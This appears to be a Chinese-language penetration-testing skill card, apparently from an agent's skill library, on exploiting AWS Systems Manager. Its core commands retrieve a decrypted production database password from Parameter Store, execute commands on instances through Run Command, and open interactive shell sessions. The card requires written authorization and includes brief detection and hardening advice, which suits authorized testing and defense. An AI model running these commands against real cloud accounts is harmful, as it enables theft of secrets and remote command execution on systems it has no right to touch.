---
title: "AWS：SSM 参数与命令执行（利用）"
severity: critical
product: ""
versions: ""
ports: ""
keywords: "aws,ssm,参数与命令执行,利用,next-gen,cloud,aws-ssm-attack,md,｜云安全·攻击利用阶段｜parameter,store,明文参数,run,command,配置泄露与命令通道,——,利用手法"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/cloud/aws-ssm-attack.md"
---

# AWS：SSM 参数与命令执行（利用）

> 域：云安全 · 阶段：攻击利用 · 难度：进阶
> 定位：Parameter Store 明文参数 + Run Command = 配置泄露与命令通道 —— 利用手法

## 目标与场景
基于侦察结果实施最小化利用验证，每步留证据（命令+输出），不破坏业务。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
aws ssm get-parameter --name /prod/db/pass --with-decryption
aws ssm send-command --document-name AWS-RunPowerShellScript --instance-ids i-x --parameters commands='whoami'
aws ssm start-session --target i-x  # shell 会话(需 session-manager-plugin)
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 命令权限不足时先确认身份与角色边界，再申请授权扩面

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：aws
- 用 skill_search 检索：ssm
- 用 skill_search 检索：利用
